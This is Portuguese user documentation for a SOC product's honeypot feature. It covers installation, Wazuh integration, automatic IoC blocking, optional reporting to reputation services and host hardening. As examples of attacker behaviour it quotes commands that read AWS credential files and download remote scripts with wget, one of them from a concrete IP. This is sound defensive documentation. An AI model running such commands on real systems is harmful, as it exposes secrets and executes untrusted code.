# Honeypots

Um honeypot é uma máquina que finge ser um servidor da organização, para que quem ataca se denuncie
antes de chegar aos servidores verdadeiros. Esta página explica o que é, como o SecVision o instala e
o liga ao Wazuh, e porque é que os endereços que lá tentam entrar acabam bloqueados na firewall.

## O que é e porque interessa

Imagine um corredor com várias portas. Uma delas é falsa: tem fechadura, tem placa, mas atrás não há
nada. Ninguém da casa tem razão para a abrir. Quem a tenta forçar mostra, só com isso, ao que vem.

Um honeypot é essa porta. Tem SSH, uma página web, uma base de dados MySQL, um Redis, um servidor de
correio, partilhas de ficheiros, e nenhum é verdadeiro. Responde de forma convincente, com a ajuda de
um modelo de inteligência artificial que corre na própria máquina, e mostra ficheiros-isco:
credenciais da AWS, chaves SSH, cópias de bases de dados, todas falsas.

A vantagem é a certeza. Num servidor verdadeiro, mil tentativas de login podem ser um utilizador que
se esqueceu da palavra-passe. Num honeypot, uma tentativa basta: ninguém legítimo lá tem conta.

## Como funciona na prática

Imagine que a equipa de segurança instala um honeypot na DMZ com o nome `honeypot-dmz-01`. Às três
da manhã acontece isto:

1. Um robô da Internet liga-se à porta 22 e experimenta `root` com seis palavras-passe diferentes.
   O honeypot aceita a sexta e mostra-lhe uma *shell* falsa.
2. O robô escreve `cat /root/.aws/credentials`. Recebe credenciais falsas, preparadas como isco.
3. Tenta descarregar um programa com `wget http://…/x.sh`. O honeypot finge que o descarregou, mas
   não vai buscar nada: regista só o endereço de onde o robô o queria trazer.

Cada passo fica escrito numa linha de registo na máquina do honeypot. O agente Wazuh lê essas linhas
e leva-as ao gestor. As regras do SecVision põem cada linha numa de duas categorias:

- **sondagem**: alguém ligou e leu o cartão de visita do serviço. Também o fazem os motores de busca
  e os projetos que medem a Internet, por isso uma sondagem sozinha não prova má intenção;
- **ação**: alguém tentou fazer alguma coisa (um login, um comando, uma injeção SQL, ler um
  ficheiro-isco, descarregar malware, usar uma ferramenta MCP). Isto já é um ataque.

De cinco em cinco minutos, o SecVision lê as ações e põe o endereço IP do robô na lista de IoC a
bloquear, por 30 dias. A firewall, que lê os feeds de IoC, bloqueia-o **na rede toda**, e não só no
honeypot: o mesmo robô deixa de conseguir chegar aos servidores verdadeiros.

Na **Gestão** de IoC, o endereço aparece com o selo **Honeypot** e o nome do honeypot que o
bloqueou, e o filtro **Origem: Honeypot** mostra só esses.

O vídeo mostra este caminho inteiro no laboratório: um ataque a sério a partir de outra máquina da
mesma rede, e dois atacantes da Internet simulados com endereços reservados para documentação.

```{video} 526-bloquear-quem-ataca-o-honeypot
```

```{figure} /_static/img/526-bloquear-quem-ataca-o-honeypot/06.jpg
:alt: Painel do Wazuh > Threat Hunting: os alertas de ação do honeypot

Painel do Wazuh > Threat Hunting: os alertas de ação do honeypot.
```

```{figure} /_static/img/526-bloquear-quem-ataca-o-honeypot/08.jpg
:alt: Proteger > SOC > Honeypots > Bloqueio dos IPs: bloqueado, aviso da whitelist e privado recusado

Proteger > SOC > Honeypots > Bloqueio dos IPs: bloqueado, aviso da whitelist e privado recusado.
```

```{figure} /_static/img/526-bloquear-quem-ataca-o-honeypot/09.jpg
:alt: IOC > Gestão: o endereço na lista a bloquear, com a origem Honeypot

IOC > Gestão: o endereço na lista a bloquear, com a origem Honeypot.
```

```{figure} /_static/img/526-bloquear-quem-ataca-o-honeypot/10.jpg
:alt: IOC > Whitelist: o aviso do honeypot sobre um endereço da casa

IOC > Whitelist: o aviso do honeypot sobre um endereço da casa.
```

## Como usar, passo a passo

**Proteger** > **SOC** > **Honeypots**

1. **Prepare as regras, uma vez.** Em **Regras no Wazuh**, carregue em **Preparar as regras**. O
   SecVision cria um registo de deteção com as regras do honeypot e com dez linhas de exemplo. Abra-o
   em [Regras de deteção](detection-rules.md) e aplique-o. Esse ecrã faz a cópia de segurança, a
   validação, o reinício do gestor e o teste com os exemplos, e repõe o que lá estava se algo falhar.

   ```{video} 524-as-regras-do-honeypot
   ```

   ```{figure} /_static/img/524-as-regras-do-honeypot/01.jpg
   :alt: Painel do Wazuh > Ruleset Test, antes: o evento é lido, mas nenhuma regra do honeypot dispara

   Painel do Wazuh > Ruleset Test, antes: o evento é lido, mas nenhuma regra do honeypot dispara.
   ```

   ```{figure} /_static/img/524-as-regras-do-honeypot/10.jpg
   :alt: Painel do Wazuh > Ruleset Test, depois: o ficheiro-isco lido dispara a regra do honeypot, com nível 12

   Painel do Wazuh > Ruleset Test, depois: o ficheiro-isco lido dispara a regra do honeypot, com nível 12.
   ```

2. **Escolha a máquina.** Tem de ser uma máquina dedicada, sem dados nem serviços reais: Debian 12 ou
   13, Ubuntu 22.04 ou 24.04, Rocky, Alma ou RHEL 9, em x86_64, com 4 GB de RAM (2 GB sem a IA) e
   8 GB livres em disco.
3. **Gere o comando.** Em **Instalar um honeypot**:
   - dê-lhe um nome;
   - escolha os protocolos que quer que ele finja ter;
   - escolha a porta nova do SSH verdadeiro;
   - diga se quer respostas geradas pela IA local.

   Depois carregue em **Gerar o comando**. O comando é válido durante uma hora.
4. **Corra o comando na máquina,** numa sessão com terminal (por exemplo, `ssh -t`). O instalador
   pergunta cinco coisas, uma de cada vez, e explica cada uma antes de perguntar:
   1. instalar o *Docker* do repositório oficial;
   2. passar o SSH verdadeiro para a porta nova;
   3. levantar o honeypot;
   4. instalar o agente Wazuh pela rede privada (VPN);
   5. mandar o agente ler os registos do honeypot.

   No fim escreve um evento de teste, que prova que o caminho até ao gestor funciona.

   ```{video} 525-instalar-um-honeypot
   ```

   ```{figure} /_static/img/525-instalar-um-honeypot/06.jpg
   :alt: Proteger > SOC > Honeypots > Instalar um honeypot: o comando gerado e as cinco perguntas

   Proteger > SOC > Honeypots > Instalar um honeypot: o comando gerado e as cinco perguntas.
   ```

   ```{figure} /_static/img/525-instalar-um-honeypot/13.jpg
   :alt: O instalador, no terminal da máquina: «Conseguiu entrar pela porta nova?»

   O instalador, no terminal da máquina: «Conseguiu entrar pela porta nova?».
   ```

   ```{figure} /_static/img/525-instalar-um-honeypot/19.jpg
   :alt: O resumo do instalador

   O resumo do instalador.
   ```

5. **Confirme.** Passados alguns minutos, a lista mostra o agente **Ligado** e a hora do
   **autoteste**. Em **Opções** pode mudar os dias de bloqueio, ou passar a bloquear também as
   sondagens.

   ```{figure} /_static/img/525-instalar-um-honeypot/20.jpg
   :alt: Proteger > SOC > Honeypots: o honeypot ligado, com a hora do último autoteste

   Proteger > SOC > Honeypots: o honeypot ligado, com a hora do último autoteste.
   ```

6. **Num Debian 13, a máquina fica também endurecida.** Depois dos cinco passos, o instalador continua com o
   endurecimento da máquina pelo **CIS Level 1 Server**, um passo de cada vez e com «não» por omissão:
   1. mede a máquina com o Lynis e o OpenSCAP;
   2. liga as atualizações de segurança automáticas;
   3. dá dono aos ficheiros do honeypot e fecha os registos, o cron e o relógio;
   4. aplica os parâmetros do núcleo do CIS, sem desligar o encaminhamento de que o Docker precisa, e liga o
      AppArmor no arranque;
   5. aplica a política de palavras-passe, de sessões e do sudo;
   6. endurece o SSH verdadeiro (só com chave, se houver uma), com reposição automática se não confirmar;
   7. liga a firewall, também com reposição automática;
   8. liga o fail2ban, só no SSH verdadeiro;
   9. mede de novo e agenda uma medição todas as semanas.

   Num Debian 13 limpo, o Lynis passou de 69 para 84 e o CIS Level 1 Server de 65,9 % para 95,9 %. Na lista,
   cada honeypot mostra uma pastilha com as três medições. Em **Opções** vê-se a última medição por extenso e
   as regras do CIS que falham de propósito, cada uma com a razão. Num honeypot já instalado, os mesmos passos
   correm com `sudo bash /opt/secvision-honeypot/honeypot-instalar.sh --endurecer`.

   ```{figure} /_static/img/honeypots/endurecimento.jpg
   :alt: Proteger > SOC > Honeypots: a pastilha do endurecimento e, em Opções, a medição e as exceções declaradas do CIS

   Proteger > SOC > Honeypots: a pastilha do endurecimento (CIS, Lynis e SCA do Wazuh) e, em Opções, a última
   medição e as regras do CIS que falham de propósito, com a razão.
   ```

7. **Opcional: denuncie os atacantes a plataformas externas.** Na instalação, nada sai do honeypot
   para fora da organização. Se quiser partilhar os IPs que o atacam com plataformas de reputação,
   para que outras organizações os bloqueiem também, siga o cartão **Denúncias a plataformas
   externas**:
   1. **Crie as contas e tire as chaves.** A tabela do cartão diz onde, plataforma a plataforma:
      AbuseIPDB, AlienVault OTX, Blocklist.de e VirusTotal.
   2. **Copie a lista de exclusão.** O cartão faz a lista a partir da whitelist, com os IPs e as
      gamas públicos, numa linha pronta a colar.
   3. **Corra o comando na máquina do honeypot,** numa sessão com terminal:
      `sudo bash /opt/secvision-honeypot/honeypot-instalar.sh --denuncias`. Primeiro pede a lista de
      exclusão. Depois pergunta cada plataforma, uma de cada vez, com «não» por omissão, e lê as
      chaves sem as mostrar. No fim mede, de dentro do contentor, o que ficou ligado.

   O mesmo comando muda uma plataforma, ou desliga tudo e apaga as chaves. Uma reinstalação mantém
   as escolhas que estiverem feitas.

   ```{figure} /_static/img/honeypots/denuncias-cartao.jpg
   :alt: Proteger > SOC > Honeypots > Denúncias a plataformas externas: os três passos, o comando, a lista de exclusão e as plataformas

   Proteger > SOC > Honeypots > Denúncias a plataformas externas: os três passos, o comando, a lista
   de exclusão e o que sai para cada plataforma.
   ```

8. **Veja os ataques, filtre-os e abra-os no Wazuh.** O cartão **Ataques** mostra o que os honeypots
   viram, lido do Wazuh:
   - **Filtros:** honeypot, período (até 90 dias), tipo de ataque, protocolo, regra, IP e país. Por
     cima da tabela, os tipos, protocolos, países, regras e IPs mais ativos filtram ao clicar.
   - **Detalhe:** uma linha abre o evento inteiro, como o honeypot o escreveu: o utilizador e a
     palavra-passe tentados, o comando, o caminho pedido, a técnica do MITRE ATT&CK.
   - **No Wazuh:** a ligação de cada linha abre esse alerta no painel do Wazuh, e **Ver estes alertas no
     Wazuh** abre a mesma consulta que está no ecrã. Um admin declara uma vez o endereço do painel, o
     que abre no browser, que não é o da API.
   - **O país** vem de uma base instalada no próprio SecVision: nenhum endereço é enviado para fora.
   - Na lista dos bloqueios, clicar num IP filtra os ataques desse IP.

9. **Mude o modelo de IA, o nome falso ou a porta do SSH verdadeiro, sem reinstalar.** Em **Opções**,
   a secção **Mudar a máquina do honeypot** mostra os três valores em vigor. Escolha o novo e carregue
   em **Aplicar no honeypot**. O SecVision manda o pedido ao agente pela resposta ativa do Wazuh, e a
   máquina valida-o, aplica-o e responde. O estado passa de **Enviado** a **Aplicado**, ou a **Falhou**
   com o motivo.
   - **O nome falso** é o que a shell falsa mostra a quem lá entra. Muda em segundos.
   - **Os protocolos ligados:** marque os que o honeypot deve fingir ter. A máquina abre e fecha as
     portas e reinicia o honey-ai. Um protocolo cuja porta outro programa já ocupa não se liga, e a
     máquina diz qual. Uma porta nova também tem de chegar à máquina: veja a firewall ou o
     encaminhamento da rede à frente dela.
   - **O modelo** tem de ser descarregado primeiro, e pode levar até meia hora. Se o download falhar, o
     modelo de antes continua a responder.
   - **A porta** tem um passo a mais. A máquina abre a nova ao lado da atual, e o estado fica **À espera
     da sua confirmação**. Abra uma sessão SSH pela porta nova e, **sem a fechar**, carregue em **Já
     entrei pela porta nova**. A máquina só fecha a porta antiga se vir essa sessão. Se ninguém
     confirmar em 30 minutos, volta sozinha à porta de antes. **Cancelar** volta já.

   Um honeypot instalado antes desta função responde **Sem resposta**. Nesse caso, descarregue o
   instalador (botão em **Instalar um honeypot**) e corra-o na máquina com
   `sudo bash secvision-honeypot-instalar.sh --aceitar-gestao`.

   ```{figure} /_static/img/honeypots/mudar-maquina.jpg
   :alt: Proteger > SOC > Honeypots > Opções > Mudar a máquina do honeypot: o modelo aplicado e a porta nova à espera de confirmação

   Proteger > SOC > Honeypots > Opções > Mudar a máquina do honeypot: o modelo já aplicado e a mudança
   de porta à espera da confirmação, com o aviso de que a máquina ainda não viu ninguém entrar pela nova.
   ```

## Regras importantes e o porquê de existirem

**O SecVision nunca instala nada sozinho.** Gera um comando que expira ao fim de uma hora, e o
instalador pede autorização para cada passo, com «não» como resposta por omissão. Sem uma pessoa ao
terminal, recusa-se a correr. Um honeypot muda muito a máquina e abre portas à Internet, e isso tem
de ser uma decisão de quem a administra, tomada passo a passo.

**Uma máquina dedicada, nunca um servidor de produção.** O honeypot atrai ataques de propósito. Num
servidor com dados reais, abria a porta a quem devia denunciar. Por isso o instalador recusa correr
num gestor Wazuh e no servidor do SecVision.

**Mudar a porta do SSH verdadeiro nunca o tranca fora.** A porta antiga só fecha quando a máquina vê
uma sessão aberta pela nova, de alguém que entrou depois do pedido. Não chega carregar no botão. Sem
essa prova, ao fim de 30 minutos volta tudo ao que era. É a mesma regra da instalação, agora sem
ninguém ao terminal da máquina.

**Um pedido de mudança é dados, nunca um comando.** A máquina aceita só as três mudanças declaradas,
os modelos da lista e portas que não sejam de um protocolo do honeypot, e recusa o resto. Para os
pedidos chegarem, o perfil de agente **Honeypot** deixa ligada a resposta ativa do Wazuh. Isso não
abre a máquina ao gestor: os outros scripts de resposta ativa são apagados na instalação, e o do
SecVision só faz estas três mudanças.

**O SSH verdadeiro só sai da porta 22 depois de confirmar.** Os atacantes procuram SSH na 22. Para o
SSH falso ficar lá, o verdadeiro passa para outra porta. O instalador põe-no a escutar nas duas e
pede-lhe que abra outra sessão pela porta nova. Só fecha a 22 quando disser que conseguiu entrar.
Assim nunca fica trancado fora da máquina. Se disser que não, o SSH falso fica na 2222 e o resto
continua.

**Um endereço da whitelist não é bloqueado: fica um aviso.** Se um endereço da casa, ou de um sistema
do catálogo, ataca um honeypot, bloqueá-lo na firewall podia cortar um serviço da própria
organização. Também pode querer dizer que essa máquina foi comprometida. As duas hipóteses pedem uma
pessoa, por isso o aviso aparece em **Inteligência** > **IOC** > **Whitelist** e na pastilha da barra
de cima.

**O servidor de onde o atacante manda descarregar também é bloqueado, mas só pelo IP.** Quando um
atacante pede ao honeypot que descarregue um programa (por exemplo `wget http://91.240.165.44:48222/i`),
esse endereço é infraestrutura dele: entra na lista a bloquear com as mesmas regras do atacante, e a
descrição diz quem o pediu. Um nome (`http://exemplo.pt/…`) não se bloqueia daqui: os atacantes
descarregam muitas vezes de alojamentos legítimos (GitHub, pastebin, CDNs), e bloquear o nome na
firewall cortava-o à organização inteira. O URL fica no detalhe do ataque.

**Os endereços privados e reservados nunca se bloqueiam, mas deixam um aviso.** Bloquear um `10.x`
ou um `192.168.x` na firewall podia cortar a rede interna. Mas um ataque vindo de dentro é o que
mais importa: ou uma máquina da casa foi comprometida, ou alguém de dentro anda a experimentar. Por
isso abre o mesmo aviso que um IP da whitelist, na pastilha da barra de cima e em **Inteligência ›
IOC › Whitelist**, marcado como não bloqueável, e alguém tem de o marcar como visto. É um caso para a
resposta a incidentes, e não uma linha da lista de IoC.

**Um IP que alguém retirou da lista não volta pelo mesmo honeypot.** Se uma pessoa decidiu que aquele
endereço não devia ser bloqueado, o honeypot não a desautoriza no ciclo seguinte. O fim natural do
prazo não conta como retirar: se o endereço voltar a atacar depois de expirar, volta a ser bloqueado.

**As sondagens não se bloqueiam por omissão.** Ligar a uma porta e ler o cartão de visita é o que
fazem os motores de busca e os projetos que medem a Internet. Bloqueá-los a todos enchia a lista de
IoC sem ganho. Ligue a opção só num honeypot onde nem isso devia acontecer, por exemplo um que esteja
numa rede interna.

**Nada do que o atacante escreve sai da máquina.** A IA do honeypot corre na própria máquina. Por
omissão, o honeypot não denuncia endereços a plataformas externas e não descarrega o malware que o
atacante tenta trazer: regista só o endereço de onde o tentou trazer. As duas coisas podem ligar-se,
como se explica a seguir, e mesmo assim o texto do atacante nunca sai.

**As denúncias a plataformas externas são opcionais e ligam-se na própria máquina.** As chaves das
plataformas são segredos da organização. Ficam só na máquina do honeypot, num ficheiro que só o
administrador lê, e nunca passam pelo SecVision, onde seriam mais um segredo a guardar. O que sai em
cada denúncia é o IP, a porta, a categoria e uma frase fixa por protocolo. Nunca sai o que o atacante
escreveu, porque pode trazer dados de terceiros e não acrescenta nada à reputação do IP.

**A lista de exclusão existe porque o honeypot não vê a whitelist.** Um teste de intrusão contratado,
ou um endereço público da própria organização, seria denunciado ao mundo como um ataque. Se uma
entrada da lista estiver mal escrita, o honeypot desliga todas as denúncias e diz porquê, porque uma
proteção que se julga ligada e não está é pior do que nenhuma.

**O DShield não se oferece.** O SANS ISC recebe os registos por e-mail, identificados pelo número da
conta, e o caminho que o honey-ai usa não está na documentação do ISC. Oferecer uma opção que
provavelmente não chega a lado nenhum seria pior do que não a oferecer.

**O VirusTotal obriga a ligar o descarregador de amostras.** Para haver uma amostra a analisar, o
honeypot tem de ir buscar o ficheiro que o atacante pede, e isso põe malware no disco da máquina.
Por isso são três perguntas separadas, cada uma com o seu aviso: descarregar, consultar e enviar.

**Um honeypot é atacado de propósito, por isso a máquina por baixo tem de estar fechada.** O honeypot é falso,
mas a máquina é verdadeira. Se alguém escapar do contentor, ou se aparecer uma falha no Docker, ela é a próxima
linha de defesa. Por isso o endurecimento segue uma referência pública, o CIS Level 1 Server, e é **medido**
com duas ferramentas independentes, antes e depois e todas as semanas. Uma medida que uma atualização desfaça
aparece na medição seguinte, em vez de ficar escondida.

**Algumas regras do CIS falham de propósito, e cada uma diz porquê.** Desligar o encaminhamento IPv4 faria o
honeypot deixar de responder, porque o Docker precisa dele. A porta 25 é o SMTP falso do honeypot. Uma
palavra-passe no GRUB deixaria a máquina parada no arranque depois de uma atualização. O AIDE faria o mesmo que
o FIM do agente Wazuh já faz. Em vez de esconder estas falhas, o ecrã mostra-as com a razão, para quem audita
distinguir uma escolha de um esquecimento. Uma falha que não esteja nessa lista é um defeito, e a medição di-lo
pelo nome.

**O SSH verdadeiro e a firewall nunca o deixam trancado fora.** Antes de aplicar, o instalador arma uma
reposição automática: se não confirmar que entrou por uma sessão nova, o SSH volta ao que era em 5 minutos e a
firewall desliga-se em 3. A palavra-passe do SSH só deixa de servir se a sua conta tiver uma chave.

**Para desfazer,** corra `sudo bash /opt/secvision-honeypot/honeypot-instalar.sh --remover`. O
instalador pergunta antes de parar os contentores e antes de tirar a leitura do agente. Os registos,
o *Docker* e o agente ficam. O endurecimento também fica, a menos que responda que sim a «Tirar o
endurecimento?», porque protege a máquina mesmo sem o honeypot. O SSH também não volta sozinho para a 22, porque isso deixava a máquina
sem SSH falso e com o verdadeiro exposto de novo. O guia do administrador explica como o voltar à 22.

